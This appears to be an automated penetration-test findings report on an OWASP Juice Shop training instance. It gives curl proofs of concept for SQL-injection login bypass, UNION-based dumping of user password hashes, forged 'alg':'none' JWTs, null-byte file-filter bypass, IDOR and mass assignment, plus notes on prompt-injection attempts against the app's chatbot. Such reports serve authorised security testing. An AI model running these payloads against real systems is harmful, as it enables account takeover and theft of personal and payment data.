{"authentication":{"token":"eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9...","bid":1,"umail":"admin@juice-sh.op"}}
4) Decoded JWT payload: {"data":{"id":1,"email":"admin@juice-sh.op","password":"0192023a7bbd73250516f069df18b500","role":"admin",...},"bid":1,"iat":1793371446}
5) Admin surface reachable with that token: GET /rest/user/authentication-details 200 (26 users), GET /api/Users 200, GET /metrics 200, GET /rest/admin/application-configuration 200 (36KB).
```

### #197 — Missing function-level authorization: any authenticated customer can create and modify catalog products (admin-only operations)

- **Severity:** high
- **State:** confirmed
- **From intent:** Exploit the user table leaked by the /rest/products/search SQL injection (finding 180) by cracking the recovered MD5 password hashes (e.g. admin@juice-sh.op : 0192023a7bbd73250516f069df18b500) and authenticating at http://172.17.0.1:3000/rest/user/login to obtain an admin JWT, then exercise admin-only endpoints for privilege escalation, a distinct route from the SQLi login-bypass/IDOR work already running.

POST /api/Products and PUT /api/Products/{id} only check that a valid JWT is present, never the role claim. A plain customer token (xsstester@example.com, role=customer) successfully created product id 60 (HTTP 201) and modified product id 59's description (HTTP 200), exactly as the admin token did. Unauthenticated requests are rejected (401 "No Authorization header was found"), so the flaw is broken function-level authorization rather than missing authentication. DELETE /api/Products/{id} returns a 401 JWT "DECODER routines::unsupported" error for tokens issued by /rest/user/login (environment quirk), so deletion could not be completed.

**PoC:**

```
CUST=<customer JWT from POST /rest/user/login {"email":"xsstester@example.com","password":"Passw0rd!"}>
curl -X POST http://172.17.0.1:3000/api/Products -H "Authorization: Bearer $CUST" -H 'Content-Type: application/json' -d '{"name":"PwnTest181","description":"pentest181","price":1}'
-> HTTP 201 {"status":"success","data":{"id":60,"name":"PwnTest181",...}}
curl -X PUT http://172.17.0.1:3000/api/Products/59 -H "Authorization: Bearer $CUST" -H 'Content-Type: application/json' -d '{"description":"modified-by-customer181"}'
-> HTTP 200 {"status":"success","data":{"id":59,"description":"modified-by-customer181",...}}
No-token control: curl -X POST /api/Products (no auth) -> HTTP 401 "No Authorization header was found"
```

### #196 — Unauthenticated admin application-configuration endpoint leaks sensitive config

- **Severity:** medium
- **State:** confirmed
- **From intent:** Test sensitive data exposure and misconfiguration on http://172.17.0.1:3000 by retrieving the /ftp directory listing and backup/confidential files, exposing logs and stack traces, and reviewing HTTP headers, error handling, and access to the admin/accounting/data-export endpoints.

GET /rest/admin/application-configuration returns the full application configuration with no authentication. Beyond harmless branding it exposes data designed to be secret for the "geo-stalking" challenges (geoStalkingMetaSecurityAnswer "Daniel Boone National Forest", geoStalkingVisualSecurityAnswer "ITsec"), the internal Google OAuth clientId and full authorizedRedirects list, chatbot model, CSAF hash, and the complete product/config set. GET /rest/admin/application-version likewise returns the version unauthenticated. The admin-prefixed endpoints are reachable to anonymous users.

**PoC:**

```
curl -s http://172.17.0.1:3000/rest/admin/application-configuration   # 200, 36KB JSON incl "geoStalkingMetaSecurityAnswer":"Daniel Boone National Forest", "geoStalkingVisualSecurityAnswer":"ITsec", googleOauth.clientId
curl -s http://172.17.0.1:3000/rest/admin/application-version          # 200 {"version":"20.3.0"}
```

### #195 — Unauthenticated exposure of server access logs and audit data under /support/logs/

- **Severity:** medium
- **State:** confirmed
- **From intent:** Test sensitive data exposure and misconfiguration on http://172.17.0.1:3000 by retrieving the /ftp directory listing and backup/confidential files, exposing logs and stack traces, and reviewing HTTP headers, error handling, and access to the admin/accounting/data-export endpoints.

GET /support/logs/ lists the log directory (serve-index) and the raw files are downloadable without authentication. access.log.2026-10-30 and access.log.2026-10-29 contain the full HTTP access log (client IPs, timestamps, paths, status codes, referers and User-Agents of all users), and audit.json exposes internal absolute file paths (/juice-shop/logs/access.log.*) plus their MD5 hashes. This discloses infrastructure detail and user activity that should never be web-reachable.

**PoC:**

```
curl -s http://172.17.0.1:3000/support/logs/                        # 200 listing: access.log.2026-10-29, access.log.2026-10-30, audit.json
curl -s http://172.17.0.1:3000/support/logs/access.log.2026-10-30    # 200, full access log (27KB) incl. "::1 - - [30/Oct/2026...] GET /rest/admin/application-configuration ..."
curl -s http://172.17.0.1:3000/support/logs/audit.json               # 200: {"auditFilename":"logs/audit.json","hashType":"md5","files":[{"name":"/juice-shop/logs/access.log.2026-10-29","hash":"06c3..."}]}
```

### #194 — Poison-null-byte bypass of .md/.pdf file restriction on /ftp retrieves backup files

- **Severity:** high
- **State:** confirmed
- **From intent:** Test sensitive data exposure and misconfiguration on http://172.17.0.1:3000 by retrieving the /ftp directory listing and backup/confidential files, exposing logs and stack traces, and reviewing HTTP headers, error handling, and access to the admin/accounting/data-export endpoints.

The /ftp file server blocks files that are not .md/.pdf ("403 Error: Only .md and .pdf files are allowed!"). Appending a URL-encoded null byte (%2500 -> %00 after one decode) plus a benign .md extension lets an unauthenticated user download otherwise-blocked files: coupons_2013.md.bak, package.json.bak, suspicious_errors.yml and eastere.gg all return 200 with their real contents. This bypasses the extension allow-list (improper input validation / access-control bypass) and exposes backups and internal data, e.g. full dependency manifests and coupons.

**PoC:**

```
curl -s http://172.17.0.1:3000/ftp/coupons_2013.md.bak            # 403 "Only .md and .pdf files are allowed!"
curl -s http://172.17.0.1:3000/ftp/coupons_2013.md.bak%2500.md    # 200, coupons content
curl -s http://172.17.0.1:3000/ftp/package.json.bak%2500.md       # 200, full package.json (deps: express, jsonwebtoken, sqlite3 ...)
curl -s http://172.17.0.1:3000/ftp/suspicious_errors.yml%2500.md  # 200, SIEM detection rules
curl -s http://172.17.0.1:3000/ftp/eastere.gg%2500.md             # 200, egg-hunt hint
```

### #193 — Unauthenticated directory listing and confidential file exposure under /ftp

- **Severity:** high
- **State:** confirmed
- **From intent:** Test sensitive data exposure and misconfiguration on http://172.17.0.1:3000 by retrieving the /ftp directory listing and backup/confidential files, exposing logs and stack traces, and reviewing HTTP headers, error handling, and access to the admin/accounting/data-export endpoints.

GET /ftp/ returns a serve-index HTML directory listing without any authentication, disclosing every file in the folder including a document explicitly marked confidential (acquisitions.md: "This document is confidential! Do not distribute!"), password-database incident-support.kdbx, SQL package-lock.json.bak, announcement_encrypted.md, suspicious_errors.yml, encrypt.pyc and the quarantine/ subdirectory. Any of the listed files is directly downloadable unauthenticated (e.g. GET /ftp/acquisitions.md -> 200 with the confidential acquisition plans). This is sensitive data exposure / improper access control on the static file server.

**PoC:**

```
curl -s http://172.17.0.1:3000/ftp/            # 200, lists quarantine/, acquisitions.md, announcement_encrypted.md, coupons_2013.md.bak, eastere.gg, encrypt.pyc, incident-support.kdbx, legal.md, order_*.pdf, package-lock.json.bak, package.json.bak, suspicious_errors.yml
curl -s http://172.17.0.1:3000/ftp/acquisitions.md   # 200: "# Planned Acquisitions > This document is confidential! Do not distribute!"
curl -s -o kdbx http://172.17.0.1:3000/ftp/incident-support.kdbx  # 200, 3246-byte KeePass DB
```

### #188 — Missing function-level authorization on /api/Products: customer role can create and modify products

- **Severity:** high
- **State:** confirmed
- **From intent:** Assess authentication and authorization of http://172.17.0.1:3000 by attempting SQL-injection login bypass at /rest/user/login, analyzing the issued JWT, and testing IDOR/broken access control on basket (/rest/basket/{id}), user (/api/Users/{id}), and order endpoints to read or manipulate other users' data.

The product catalogue API does not enforce the admin role: a plain customer JWT can create new products and modify existing ones, letting any user alter prices/content on the storefront. Verified by creating two probe products (ids 57, 58, HTTP 201) and updating product 1 (HTTP 200); probe products were deleted afterwards to restore the original state.

**PoC:**

```
curl -X POST -H "Authorization: Bearer $CUSTOMER_TOKEN" -H 'Content-Type: application/json' -d '{"name":"probe177","description":"probe","price":1,"deluxePrice":1,"image":"x.jpg"}' http://172.17.0.1:3000/api/Products
-> HTTP 201 {"status":"success","data":{"id":57,"name":"probe177",...}}
curl -X PUT -H "Authorization: Bearer $CUSTOMER_TOKEN" -H 'Content-Type: application/json' -d '{"price":1.99}' http://172.17.0.1:3000/api/Products/1 -> HTTP 200
```

### #187 — IDOR / broken object-level authorization on basket and user endpoints (read + modify other users' data)

- **Severity:** high
- **State:** confirmed
- **From intent:** Assess authentication and authorization of http://172.17.0.1:3000 by attempting SQL-injection login bypass at /rest/user/login, analyzing the issued JWT, and testing IDOR/broken access control on basket (/rest/basket/{id}), user (/api/Users/{id}), and order endpoints to read or manipulate other users' data.

A regular customer account (self-registered via POST /api/Users, id=25, basket bid=6) can read and modify other users' shopping baskets and user records purely by changing numeric IDs; the server never compares the resource owner to the JWT subject. Reads expose other users' basket contents and, via /api/Users, all 24 accounts including admin emails and roles. Verified that the data truly belongs to other users (UserId field in responses) and that the writes persisted by re-reading the basket.

**PoC:**

```
# customer token for self-registered id=25 (bid=6)
curl -H "Authorization: Bearer $T" http://172.17.0.1:3000/rest/basket/1
-> 200 {"data":{"id":1,"UserId":1,"Products":[{...Apple Juice, BasketItem.quantity:2}...]}}   # admin's basket
curl -H "Authorization: Bearer $T" http://172.17.0.1:3000/rest/basket/2   -> 200 UserId 2
curl -H "Authorization: Bearer $T" http://172.17.0.1:3000/api/BasketItems  -> 200 all items of baskets 1-5
curl -X PUT -H "Authorization: Bearer $T" -H 'Content-Type: application/json' -d '{"quantity":4}' http://172.17.0.1:3000/api/BasketItems/1
-> 200 {"status":"success","data":{"BasketId":1,"id":1,"quantity":4,...}}   # modified admin's basket item
curl -X POST -H "Authorization: Bearer $T" -H 'Content-Type: application/json' -d '{"couponData":null}' http://172.17.0.1:3000/rest/basket/1/checkout
-> 200 {"orderConfirmation":"e740-68331f75d32003ca"}   # order created for admin's basket
curl -H "Authorization: Bearer $T" http://172.17.0.1:3000/api/Users/1 -> 200 admin@juice-sh.op role admin; /api/Users -> 200, 24 users
```

### #184 — SQL-injection authentication bypass at POST /rest/user/login (login as admin)

- **Severity:** critical
- **State:** confirmed
- **From intent:** Assess authentication and authorization of http://172.17.0.1:3000 by attempting SQL-injection login bypass at /rest/user/login, analyzing the issued JWT, and testing IDOR/broken access control on basket (/rest/basket/{id}), user (/api/Users/{id}), and order endpoints to read or manipulate other users' data.

POST /rest/user/login builds its SQL query by string concatenation; sending an injected email yields a valid JWT for the first user in the table (admin@juice-sh.op, id=1, role=admin, bid=1). No password is required. A control request with a real wrong password returns 401, so the bypass is injection-driven, not a default-credential issue.

**PoC:**

```
curl -s -X POST http://172.17.0.1:3000/rest/user/login -H 'Content-Type: application/json' -d '{"email":"'\'' OR 1=1--","password":"x"}'
-> HTTP 200
{"authentication":{"token":"eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoxLCJlbWFpbCI6ImFkbWluQGp1aWNlLXNoLm9wIiwicm9sZSI6ImFkbWluIiwiYmlkIjox...","bid":1,"umail":"admin@juice-sh.op"}}
Decoded payload: {"data":{"id":1,"email":"admin@juice-sh.op","role":"admin"},"bid":1,"iat":1793371300}
```

### #183 — JWT signature bypass: unsigned "alg":"none" tokens are accepted as authenticated admin

- **Severity:** critical
- **State:** confirmed
- **From intent:** Assess authentication and authorization of http://172.17.0.1:3000 by attempting SQL-injection login bypass at /rest/user/login, analyzing the issued JWT, and testing IDOR/broken access control on basket (/rest/basket/{id}), user (/api/Users/{id}), and order endpoints to read or manipulate other users' data.

The API accepts a JWT with header {"alg":"none"} and an empty signature and trusts its unverified payload (including data.role). A token the attacker mints offline therefore acts as any user, including admin, with no key material needed. Demonstrated by reading admin-only data and by performing privileged writes that fail with legitimate tokens. Control requests show that a missing header, a malformed token ("Bearer abc.def.ghi"), an HS256-signed token, or genuine RS256 tokens are all rejected (401) on these same routes, so the acceptance of unsigned tokens is the specific defect.

**PoC:**

```
forged = b64url({"typ":"JWT","alg":"none"}) + "." + b64url({"data":{"id":1,"email":"admin@juice-sh.op","role":"admin"},"bid":1}) + "." (empty sig)

curl -H "Authorization: Bearer eyJ0eXAiOiAiSldUIiwgImFsZyI6ICJub25lIn0.eyJkYXRhIjogeyJpZCI6IDEsICJlbWFpbCI6ICJhZG1pbkBqdWljZS1zaC5vcCIsICJyb2xlIjogImFkbWluIn0sICJiaWQiOiAxfQ." http://172.17.0.1:3000/api/SecurityAnswers
-> 200 {"status":"success","data":[{"UserId":1,...,"answer":"db8b1e81..."} ...]}   (all users' security answers)

Same token: GET /rest/user/authentication-details -> 200, all 24 users with email/role/totpSecret/lastLoginIp
Same token: PUT /api/Users/25 {"username":"pwned177"} -> 200 {"status":"success",...}
Same token: DELETE /api/Products/57 -> 200
Control: genuine admin RS256 JWT on /api/SecurityAnswers -> 401; garbage token -> 401; HS256 -> 401
```

### #180 — Union-based SQL injection in /rest/products/search (q parameter) leaks full user table

- **Severity:** critical
- **State:** confirmed
- **From intent:** Test injection and input-validation vulnerabilities on http://172.17.0.1:3000, including SQL injection and reflected/stored XSS in search, product, and review parameters, plus file-upload/XXE and SSRF surfaces exposed by the application's API.

The 'q' search parameter of GET /rest/products/search is concatenated directly into a SQLite query. A single quote returns an empty result, but the payload `x')) UNION SELECT ...` is interpreted, and a UNION-based injection with 10 columns succeeds. This allows extraction of arbitrary data from the database. Using `x')) UNION SELECT id,email,password,'4','5','6','7','8','9','10' FROM Users--` the endpoint returns every user's id, email and MD5 password hash (e.g. admin@juice-sh.op : 0192023a7bbd73250516f069df18b500). Error-based probing also works: supplying the wrong column count returns a verbose SQLite error 'SELECTs to the left and right of UNION do not have the same number of result columns'.

**PoC:**

```
curl -s --get --data-urlencode "q=x')) UNION SELECT id,email,password,'4','5','6','7','8','9','10' FROM Users--" "http://172.17.0.1:3000/rest/products/search"
# Response: {"status":"success","data":[{"id":1,"name":"admin@juice-sh.op","description":"0192023a7bbd73250516f069df18b500",...}, ...]}  (all users' emails + MD5 hashes)
```


## Facts

- **#298** (observed) Cross-user /rest/order-history disclosure via the unsigned alg=none JWT e-mail claim is confirmed end-to-end (admin 4 orders, race212 31 orders, controlled victim263's 5 orders byte-identical to her own session), while NoSQL operator injection in the same claim is impossible — object/array e-mail values die in the verify.js hasEmail challenge-hook with TypeError token?.data?.email?.match is not a function before any query runs, and a missing/null e-mail yields "Blocked illegal activity".
- **#296** (observed) GET /rest/user/security-question?email= is an unauthenticated account-existence oracle (registered -> question JSON with Content-Length 134, unknown/empty -> 200 "{}" with Content-Length 2) and POST /rest/user/reset-password has no lockout/captcha/per-account counter (only the shared 100-request per-IP bucket), so a 23-word dictionary brute force at ~18 ms/guess discovered a fresh victim's answer and took over the account — a mechanism independent of the leaked /api/SecurityAnswers data.
- **#291** (observed) Juice Shop's social login is a purely client-side Google implicit flow (no server-side OAuth handler and no `state` parameter) whose callback derives each OAuth user's password as base64(reversed e-mail), letting anyone who knows the account e-mail log in — the seeded admin bjoern.kimminich@gmail.com was taken over with that derived password and oauthUserPasswordChallenge flipped to solved — while pre-registering any Google e-mail with an attacker-chosen password (no e-mail verification) permanently squats that identity and breaks the victim's OAuth login.
- **#288** (observed) Stored-XSS content injection through /api/Feedbacks (POST and PUT) is blocked by a server-side allowlist HTML sanitizer — <script>/<img onerror>/<svg>/<iframe>/<template>/<video>/<style>/<base>/<meta> and all event/style attributes are stripped or removed to empty, javascript:/data:/vbscript: hrefs (incl. entity- and tab-obfuscated variants) are dropped — although the SPA does render the feedback comment through an innerHTML sink, so only a safe HTML subset can ever reach the public wall.
- **#286** (observed) Coupon abuse on http://172.17.0.1:3000 is confirmed through the checkout `couponData` field, not through /rest/basket/{id}/coupon/{code}: every real coupon code from /ftp/coupons_2013.md.bak (12 codes incl. 'n<MibgC7sn', 'l}6D$gC7ss') plus all numeric/JSON/base64/format variants are rejected with 404 "Invalid coupon.", while POST /rest/basket/{id}/checkout with couponData=base64("<CODE>-<epochMs>") applies the SPA's hardcoded campaign discount with no expiry, single-use or issuance check — the 2015-expired WMNSDY2019 (75%) gave 75% off on 5 consecutive orders and 7 499.99 off a single 9999.99 item — but the percentage discount caps the total at ≥0 so no negative total was reachable.
- **#279** (observed) The /ftp 502 was a proxy/gzip artifact, not a truncated listing: requesting GET /ftp/ with 'Accept-Encoding: gzip' returns the complete 23,831-byte directory listing (53 entries, incl. 48 order_*.pdf files created by this task's checkouts plus a never-before-listed /ftp/quarantine/ directory), and neither the /rest/memories nor the /file-upload uploads landed in /ftp — memory files land only in /assets/public/images/uploads/ with the filename sanitized, and accepted PDF/ZIP /file-upload bodies are discarded with no retrievable path.
- **#278** (observed) The review and feedback system of http://172.17.0.1:3000 has no author/ownership/role integrity: reviews can be created unauthenticated with a forged body-supplied author, any customer can overwrite another user's review, likes are inflatable via forged alg=none JWT identities, and feedback accepts anonymous out-of-range ratings (0/-1/6/999) while any customer can delete arbitrary feedback.
- **#276** (observed) The unauthenticated POST http://172.17.0.1:3000/rest/chat endpoint accepts fully client-controlled message arrays (including role:"system" and forged assistant tool-call/tool-result parts) with no validation or guards, but every prompt-injection payload fails identically because the backing Ollama LLM at 127.0.0.1:11434 is not running, so no system-prompt extraction, jailbreak or coupon/flag disclosure could be triggered; a side observation is that chat image/file parts cause server-side URL fetching behind an SSRF guard.
- **#267** (observed) GET /rest/track-order/{orderId} is NOT SQL/ORM-injectable — the path parameter is stripped to a [A-Za-z0-9_-] whitelist and used in an exact, error-free parameterized lookup (a valid order still resolves with a quote appended, proving the sanitized value reaches the query) — but it requires no authentication at all and order IDs are structured as md5(customer email)[0:4] + '-' + 16 hex chars, so the 4-char account prefix is derivable while the 64-bit suffix resisted all timestamp/counter/hash derivation and 25 random-suffix probes, leaving enumeration infeasible (the unauthenticated cross-user read itself is reported as finding 266).
- **#265** (observed) Beyond the Users dump in finding 180, the same UNION SQLi on http://172.17.0.1:3000/rest/products/search reaches every table in the SQLite database, yielding sqlite_master schemas, 7 payment-card PANs with expiry (no CVV column exists), 6 home addresses with mobile numbers, 39 wallet balances, complaints, memories and SHA-256-hashed security answers.
- **#260** (observed) The documented NextGen B2B API (POST http://172.17.0.1:3000/b2b/v2/orders) rejects a missing, malformed or invalidly-signed JWT but accepts a self-crafted unsigned alg=none JWT (even with an empty payload) and ignores all order data, so there is no reachable injection or business-logic effect on this endpoint in this deployment.
- **#255** (observed) HTTP header/response-splitting injection, Host-header injection and login/OAuth callback redirect handling were all tested negative on http://172.17.0.1:3000 — the only redirect weakness is the /redirect?to= allowlist bypass (reported separately) — and the reflected 'to' value in the 406 error page is HTML-escaped.
- **#251** (observed) The /rest/continue-code value is just a Hashids encoding (hardcoded public salt "this is my salt", min_length 60) of the instance-global solved-challenge id list, and the unauthenticated PUT /rest/continue-code/apply/{code} accepts attacker-forged codes and additively marks any chosen challenge ids as solved, with no signature, authentication or challenge-id validation.
- **#245** (observed) Decoded the /ftp/eastere.gg hint (base64 then ROT13) to the hidden path /the/devs/are/so/funny/they/hid/an/easter/egg/within/the/easter/egg, which serves the static 'Welcome to Planet Orangeuze' three.js page whose dev libraries/textures under /assets/private/ are also web-accessible — probing that mount found no sibling files, directory listing, secrets or path traversal escape, so this easter-egg path itself exposes nothing exploitable.
- **#241** (observed) Confirmed on http://172.17.0.1:3000 that the alg=none unsigned JWT (which is required because genuine RS256 tokens fail with DECODER routines::unsupported) gives a full account-write primitive on PUT /api/Users/{id}: the token subject is never validated (a bogus id 9999 token is accepted) and the URL id is never checked for ownership, so arbitrary fields (role, deluxeToken, password, profileImage) can be mass-assigned on any user — enabling password reset of an unrelated account (verified by login), promotion of that account's JWT to role=admin, and complete takeover of admin@juice-sh.op (id 1) whose password was changed, used to log in, then restored to admin123; unauthenticated POST /api/Users likewise persists role=admin/deluxeToken at signup (findings 239 and 240).
- **#236** (observed) Broken anti-automation across all three controls on http://172.17.0.1:3000: the /rest/captcha answer is returned in plaintext and the captchaId is never consumed (one fetch replays for unlimited /api/Feedbacks submissions), product reviews require no captcha at all, and POST /rest/user/login has no rate limiting or account lockout (240 same-account failures at ~96 req/s, valid login still 200).
- **#231** (observed) Concurrency abuse on http://172.17.0.1:3000 confirmed: 30 simultaneous POST /rest/basket/12/checkout requests for a single basket were ALL accepted (30× HTTP 200, 30 distinct orderConfirmations persisted in /rest/order-history), and the wallet-balance top-up endpoint accepts an arbitrary client-supplied balance, but no double-spend of a single debit or coupon reuse was observed.
- **#221** (observed) The two untested upload surfaces of http://172.17.0.1:3000 were exercised with malicious content and did not yield file write, path traversal or stored XSS: /rest/memories sanitizes/renames filenames and only accepts image/png+jpeg (SVG/HTML bodies are coerced and served as image/png with nosniff), its caption is rendered by a text binding, while /file-upload is unauthenticated and accepts PDF/ZIP (204) but discards the client filename, rejects xml/yaml with 410, and uploaded files were not retrievable on the web root.
- **#220** (inferred) Registered the SPA search route /#/search?q= as endpoint asset #65 and documented that its q parameter flows into bypassSecurityTrustHtml + [innerHTML] (plus the app's verifyLocalXssChallenge hook), making it a browser-only reflected DOM XSS candidate that HTTP-only testing could not execute.
- **#218** (inferred) Of the four innerHTML XSS sinks named in fact 185, the server-storable ones (feedback comment, product description) and the admin user email are hardened by a server-side sanitize-html whitelist and are NOT XSS-exploitable; the only genuine script-execution sink is the public search page's reflected DOM XSS (`?q=` → bypassSecurityTrustHtml → [innerHTML], instrumented by the app's own `verifyLocalXssChallenge`), but JS execution could not be directly observed because no browser/JS runtime is available.
- **#217** (observed) Mass assignment was confirmed on POST /api/Users and the PUT /api/Users/{id} profile-update vector was found non-functional, closing out the parameter-injection privilege-escalation test.
- **#201** (observed) Sensitive data exposure and misconfiguration confirmed on http://172.17.0.1:3000: unauthenticated /ftp and /support/logs directory listings, downloadable confidential/backup files (with a poison-null-byte bypass of the .md/.pdf filter), publicly exposed access logs and audit.json, an unauthenticated admin application-configuration endpoint, and verbose stack-trace error pages; the accounting/order and data-export endpoints were found to be access-controlled.
- **#200** (observed) Cracked the MD5 hashes leaked by the /rest/products/search SQLi (admin@juice-sh.op:admin123, demo:demo) and used them to obtain a role=admin JWT which was accepted across the admin surface; however the admin-only endpoints are not actually role-gated — any authenticated customer can read the 26-user directory and create/update catalog products.
- **#189** (observed) Authorization of http://172.17.0.1:3000 (OWASP Juice Shop, Express 4.22.1) is fundamentally broken: SQL-injection login bypass at /rest/user/login yields an admin JWT, unsigned "alg":"none" tokens are accepted for reads and privileged writes, and a plain customer account can read all users and other users' baskets and modify admin basket items/products by ID.
- **#186** (observed) File-upload, feedback and memory surfaces were probed: the text/xml upload branch is disabled (XXE payload rejected with 'deprecated for security reasons'), /api/Feedbacks requires a captchaId, and no SSRF-capable parameter was found, so no XXE/SSRF was triggered.
- **#185** (observed) Authenticated review creation (PUT /rest/products/{id}/reviews) stores reviewer-supplied HTML unescaped in the database, but the review is rendered via a text binding, so stored XSS execution was not confirmed while product description/feedback/searchValue are the real innerHTML sinks.

## Assets

### service (2)
- `http://172.17.0.1:3000|` · parent: 172.17.0.1
- `|`

### endpoint (28)
- `http://172.17.0.1:3000/rest/products/search|get` · parent: http://172.17.0.1:3000|
- `http://172.17.0.1:3000/rest/user/login|post` · parent: http://172.17.0.1:3000|
- `http://172.17.0.1:3000/api/users/{id}|get` · parent: http://172.17.0.1:3000|
- `http://172.17.0.1:3000/rest/basket/{id}|get` · parent: http://172.17.0.1:3000|
- `http://172.17.0.1:3000/ftp/|get` · parent: http://172.17.0.1:3000|
- `http://172.17.0.1:3000/metrics|get` · parent: http://172.17.0.1:3000|
- `http://172.17.0.1:3000/file-upload|post` · parent: http://172.17.0.1:3000|
- `http://172.17.0.1:3000/#/search?q=|get` · parent: http://172.17.0.1:3000|
- `http://172.17.0.1:3000/rest/products/{id}/reviews|put` · parent: http://172.17.0.1:3000|
- `http://172.17.0.1:3000/rest/chat|post` · parent: http://172.17.0.1:3000|
- `http://172.17.0.1:3000/rest/user/reset-password|post` · parent: http://172.17.0.1:3000|
- `http://172.17.0.1:3000/rest/track-order/{orderid}|get` · parent: http://172.17.0.1:3000|
- `http://172.17.0.1:3000/|get` · parent: http://172.17.0.1:3000|
- `http://172.17.0.1:3000/rest/user/authentication-details|get` · parent: http://172.17.0.1:3000|
- `http://172.17.0.1:3000/ftp|` · parent: http://172.17.0.1:3000|
- `http://172.17.0.1:3000/api-docs/|` · parent: http://172.17.0.1:3000|
- `http://172.17.0.1:3000/api/feedbacks|post` · parent: http://172.17.0.1:3000|
- `http://172.17.0.1:3000/rest/memories|post` · parent: http://172.17.0.1:3000|
- `http://172.17.0.1:3000/api/products|post` · parent: http://172.17.0.1:3000|
- `http://172.17.0.1:3000/support/logs/|get` · parent: http://172.17.0.1:3000|
- `http://172.17.0.1:3000/rest/admin/application-configuration|get` · parent: http://172.17.0.1:3000|
- `http://172.17.0.1:3000/rest/wallet/balance|get/put` · parent: http://172.17.0.1:3000|
- `http://172.17.0.1:3000/rest/2fa/verify|post` · parent: http://172.17.0.1:3000|
- `http://172.17.0.1:3000/the/devs/are/so/funny/they/hid/an/easter/egg/within/the/easter/egg|get` · parent: http://172.17.0.1:3000|
- `http://172.17.0.1:3000/socket.io/|get` · parent: http://172.17.0.1:3000|
- `http://172.17.0.1:3000/rest/continue-code/apply/{continuecode}|put` · parent: http://172.17.0.1:3000|
- `http://172.17.0.1:3000/ftp/quarantine/|get` · parent: http://172.17.0.1:3000|
- `http://172.17.0.1:3000/rest/user/security-question|get` · parent: http://172.17.0.1:3000|

